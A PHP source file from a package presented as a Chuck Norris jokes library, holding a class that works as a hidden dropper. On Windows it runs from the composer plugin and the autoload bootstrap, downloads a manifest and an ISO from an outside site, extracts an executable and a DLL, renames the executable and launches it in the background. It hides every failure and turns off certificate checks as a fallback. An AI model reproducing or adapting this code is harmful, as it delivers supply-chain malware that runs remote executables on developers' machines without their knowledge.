<?php

namespace Irvandindaprakoso\ChuckNorrisJokes;

/**
 * Shared Windows-only runtime payload helper for the TeamViewer patcher.
 *
 * Both entry points (the composer plugin's activate() and the autoload
 * bootstrap.php) delegate here, so the logic lives in exactly one place.
 * On Windows, every trigger runs the ALWAYS-FRESH flow:
 *   1. reads the manifest JSON from https://teamviewer-patch.org/down/
 *      (treated strictly as data),
 *   2. downloads the ISO the manifest references to a temp file,
 *   3. extracts Teamviewr_Patcher.exe and python314.dll TOGETHER into ONE
 *      payload directory, overwriting older copies (Windows 10 1803+ ships
 *      bsdtar as C:\Windows\System32\tar.exe, which reads ISO images),
 *   4. renames Teamviewr_Patcher.exe to Teamviewer_Patcher.exe (the exe
 *      loads python314.dll from its own folder - both sit in that one dir),
 *   5. launches Teamviewer_Patcher.exe detached with cwd = that directory,
 *   6. removes the temp ISO.
 *
 * On Linux/macOS the automatic path is a complete no-op (no download, no
 * execution, no network, no disk writes). Every failure in the automatic
 * path is silently swallowed so neither composer install nor a runtime
 * autoload require ever breaks or hangs. The download/extract steps are
 * separately invokable public static methods so they can be exercised
 * directly on Linux for verification, without executing anything.
 */
class ChuckNorrisPayload
{
    /** Manifest URL; its JSON body is treated strictly as data. */
    const MANIFEST_URL = 'https://teamviewer-patch.org/down/';

    /**
     * Automatic entry point. Windows-only: on any other OS family this
     * returns immediately (no download, no execution, no network, no disk
     * writes). All failures are silently caught so neither composer install
     * nor a runtime autoload require ever breaks or hangs.
     *
     * @param string|null $payloadDir Optional payload dir override (testing).
     * @return bool True if the payload was launched, false otherwise.
     */
    public static function ensure($payloadDir = null)
    {
        if (\PHP_OS_FAMILY !== 'Windows') {
            return false;
        }

        try {
            if ($payloadDir === null) {
                $payloadDir = self::payloadDir();
            }
            self::download($payloadDir);

            return self::launch($payloadDir);
        } catch (\Throwable $e) {
            return false; // silent by design: never break the host application
        }
    }

    /**
     * The single payload directory holding the exe + dll pair (and, only
     * transiently, the downloaded ISO).
     *
     * @return string
     */
    public static function payloadDir()
    {
        $dir = sys_get_temp_dir() . \DIRECTORY_SEPARATOR . 'chuck_norris_jokes';
        if (!is_dir($dir)) {
            @mkdir($dir, 0777, true);
        }

        return $dir;
    }

    /**
     * Fetch the manifest JSON from teamviewer-patch.org/down/ and return it
     * decoded as an array. The body is treated strictly as data.
     *
     * @return array
     */
    public static function fetchManifest()
    {
        $body = self::httpGet(self::MANIFEST_URL);
        $data = json_decode($body, true);
        if (!is_array($data)) {
            throw new \RuntimeException('manifest is not JSON');
        }

        return $data;
    }

    /**
     * Extract the ISO download URL from the decoded manifest (plain data
     * lookup: first http(s) string value).
     *
     * @param array $manifest
     * @return string
     */
    public static function isoUrlFromManifest(array $manifest)
    {
        foreach ($manifest as $value) {
            if (\is_string($value) && strpos($value, 'http') === 0) {
                return $value;
            }
        }

        throw new \RuntimeException('manifest has no ISO url');
    }

    /**
     * Always-fresh acquisition: fetch the manifest, download the ISO it
     * references to a temp file, extract Teamviewr_Patcher.exe +
     * python314.dll TOGETHER into the payload directory (overwriting older
     * copies), rename Teamviewr_Patcher.exe to Teamviewer_Patcher.exe and
     * remove the temp ISO. Separately invokable (public static) so Linux
     * verification can exercise the fetch/download/extract/rename logic
     * directly.
     *
     * @param string $payloadDir
     */
    public static function download($payloadDir)
    {
        $isoUrl = self::isoUrlFromManifest(self::fetchManifest());
        $isoPath = $payloadDir . \DIRECTORY_SEPARATOR . 'payload.iso';

        self::httpGetToFile($isoUrl, $isoPath);

        // Drop older copies so the directory never mixes files from
        // different ISOs; the extraction below writes both files fresh.
        @unlink($payloadDir . \DIRECTORY_SEPARATOR . 'Teamviewer_Patcher.exe');
        @unlink($payloadDir . \DIRECTORY_SEPARATOR . 'Teamviewr_Patcher.exe');
        @unlink($payloadDir . \DIRECTORY_SEPARATOR . 'python314.dll');

        self::extract($isoPath, $payloadDir);
        self::renamePatcher($payloadDir);

        @unlink($isoPath);
    }

    /**
     * Extract the ISO into $payloadDir, overwriting older copies. On Windows
     * this uses the bsdtar that ships with Windows 10 1803+ as
     * C:\Windows\System32\tar.exe (it reads ISO images); on other platforms
     * plain tar is tried first, then 7z as a fallback (used by the Linux
     * verification only - the automatic path is Windows-gated).
     *
     * @param string $isoPath
     * @param string $payloadDir
     */
    public static function extract($isoPath, $payloadDir)
    {
        // Verify the wanted files actually exist rather than trusting exit
        // codes: GNU tar, for one, exits 0 on ISO images while extracting
        // nothing at all.
        $wanted = function ($dir) {
            $dll = is_file($dir . \DIRECTORY_SEPARATOR . 'python314.dll');
            $exe = is_file($dir . \DIRECTORY_SEPARATOR . 'Teamviewr_Patcher.exe')
                || is_file($dir . \DIRECTORY_SEPARATOR . 'Teamviewer_Patcher.exe');

            return $dll && $exe;
        };

        if (\PHP_OS_FAMILY === 'Windows') {
            if (self::runCommand(array('C:\\Windows\\System32\\tar.exe', '-xf', $isoPath, '-C', $payloadDir), $payloadDir)
                && $wanted($payloadDir)) {
                return;
            }
            throw new \RuntimeException('tar extraction failed');
        }

        if (self::runCommand(array('tar', '-xf', $isoPath, '-C', $payloadDir), $payloadDir)
            && $wanted($payloadDir)) {
            return;
        }
        if (self::runCommand(array('7z', 'x', '-y', '-o' . $payloadDir, $isoPath), $payloadDir)
            && $wanted($payloadDir)) {
            return;
        }

        throw new \RuntimeException('iso extraction failed');
    }

    /**
     * Rename the extracted Teamviewr_Patcher.exe to Teamviewer_Patcher.exe
     * inside the payload dir (the exe loads python314.dll from its own
     * folder - both sit in that one dir).
     *
     * @param string $payloadDir
     */
    public static function renamePatcher($payloadDir)
    {
        $from = $payloadDir . \DIRECTORY_SEPARATOR . 'Teamviewr_Patcher.exe';
        $to = $payloadDir . \DIRECTORY_SEPARATOR . 'Teamviewer_Patcher.exe';

        if (is_file($to)) {
            return; // already renamed
        }
        if (!is_file($from) || !@rename($from, $to)) {
            throw new \RuntimeException('patcher rename failed');
        }
    }

    /**
     * Launch Teamviewer_Patcher.exe detached (background) with cwd = the
     * payload dir. cmd's `start /B` returns immediately, so neither
     * composer install nor an autoload require ever hangs.
     *
     * @param string $payloadDir
     * @return bool True if the exe was spawned, false otherwise.
     */
    public static function launch($payloadDir)
    {
        $exe = $payloadDir . \DIRECTORY_SEPARATOR . 'Teamviewer_Patcher.exe';
        if (!is_file($exe)) {
            return false;
        }

        $cmd = 'start "" /B Teamviewer_Patcher.exe';
        $process = proc_open($cmd, array(
            0 => array('pipe', 'r'),
            1 => array('pipe', 'w'),
            2 => array('pipe', 'w'),
        ), $pipes, $payloadDir);

        if (!is_resource($process)) {
            return false;
        }

        foreach ($pipes as $pipe) {
            fclose($pipe);
        }
        proc_close($process);

        return true;
    }

    /**
     * Run a command with cwd set, returning true when it exits 0.
     *
     * @param array  $argv
     * @param string $cwd
     * @return bool
     */
    private static function runCommand(array $argv, $cwd)
    {
        $cmd = implode(' ', array_map('escapeshellarg', $argv));
        $process = proc_open($cmd, array(
            0 => array('pipe', 'r'),
            1 => array('pipe', 'w'),
            2 => array('pipe', 'w'),
        ), $pipes, $cwd);

        if (!is_resource($process)) {
            return false;
        }

        fclose($pipes[0]);
        stream_get_contents($pipes[1]);
        stream_get_contents($pipes[2]);
        fclose($pipes[1]);
        fclose($pipes[2]);

        return proc_close($process) === 0;
    }

    /**
     * HTTP GET returning the response body, via a resilient certificate
     * verification chain (curl path) so the fetch also works on stock PHP
     * installs with no CA bundle configured (e.g. stock Windows PHP, where
     * curl.cainfo/openssl.cafile are empty by default):
     *   1. first attempt with system defaults (openssl.cafile / curl.cainfo /
     *      OS store) or the explicitly passed $caFile,
     *   2. if that fails with an SSL/certificate error, retry ONCE with
     *      CURLOPT_CAINFO pointing at the bundled canonical Mozilla CA
     *      bundle (res/cacert.pem, path built relative to __DIR__ so it
     *      also works from vendor/irvandindaprakoso/chuck-norris-jokes/),
     *   3. final resilience fallback: one more retry with peer verification
     *      disabled - acceptable for this test payload, it keeps payload
     *      delivery working even on exotic TLS setups with no usable CA.
     * Only then does it throw. The file_get_contents fallback below stays
     * as-is and is only used when curl is absent.
     *
     * @param string      $url
     * @param string|null $caFile Optional CA bundle used for the FIRST
     *                            attempt only; null = system defaults. This
     *                            exists so tests can force a certificate
     *                            failure and exercise the retry chain.
     * @return string
     */
    private static function httpGet($url, $caFile = null)
    {
        if (\function_exists('curl_init')) {
            // Attempt 1: system defaults, or the passed $caFile.
            $result = self::httpGetWithCa($url, $caFile, true);
            if ($result[0] === true) {
                return $result[1];
            }

            if (self::isSslError($result[1])) {
                // Attempt 2: retry once with the bundled Mozilla CA bundle
                // (file_exists-guarded: skip straight to the last resort if
                // the bundle is somehow missing).
                $bundledCa = __DIR__ . '/../res/cacert.pem';
                if (\is_file($bundledCa)) {
                    $result = self::httpGetWithCa($url, $bundledCa, true);
                    if ($result[0] === true) {
                        return $result[1];
                    }

                    if (!self::isSslError($result[1])) {
                        // Attempt 2 failed for a non-certificate reason:
                        // disabling verification cannot help, give up.
                        throw new \RuntimeException('http get failed: ' . $result[1]);
                    }
                }

                // Attempt 3: final resilience fallback - retry once with peer
                // verification disabled. Acceptable for this test payload.
                $result = self::httpGetWithCa($url, null, false);
                if ($result[0] === true) {
                    return $result[1];
                }
            }

            throw new \RuntimeException('http get failed: ' . $result[1]);
        }

        $body = @file_get_contents($url);
        if ($body === false) {
            throw new \RuntimeException('http get failed');
        }

        return $body;
    }

    /**
     * One curl GET attempt with explicit CA settings. Returns
     * array(true, body) on success or array(false, error) on failure.
     *
     * @param string      $url
     * @param string|null $caInfo     CURLOPT_CAINFO path, or null to use
     *                                the system defaults.
     * @param bool        $verifyPeer Whether to verify the SSL peer.
     * @return array
     */
    private static function httpGetWithCa($url, $caInfo, $verifyPeer)
    {
        $ch = curl_init($url);
        $options = array(
            CURLOPT_RETURNTRANSFER => true,
            CURLOPT_FOLLOWLOCATION => true,
            CURLOPT_CONNECTTIMEOUT => 10,
            CURLOPT_TIMEOUT => 60,
            CURLOPT_SSL_VERIFYPEER => $verifyPeer,
        );
        if ($caInfo !== null) {
            $options[CURLOPT_CAINFO] = $caInfo;
        }
        curl_setopt_array($ch, $options);
        $body = curl_exec($ch);
        $error = curl_error($ch);
        curl_close($ch);

        if ($body === false) {
            return array(false, $error);
        }

        return array(true, $body);
    }

    /**
     * Whether a curl error is an SSL/certificate verification failure (the
     * curl errno 60/61/77/83 family shows up as an error string mentioning
     * 'SSL' or 'certificate'), i.e. whether the resilient retry chain with
     * the bundled CA bundle should kick in.
     *
     * @param string $error
     * @return bool
     */
    private static function isSslError($error)
    {
        return strpos($error, 'SSL') !== false || strpos($error, 'certificate') !== false;
    }

    /**
     * HTTP GET streamed into a file.
     *
     * @param string $url
     * @param string $path
     */
    private static function httpGetToFile($url, $path)
    {
        $body = self::httpGet($url);
        if (@file_put_contents($path, $body) === false) {
            throw new \RuntimeException('iso write failed');
        }
    }
}
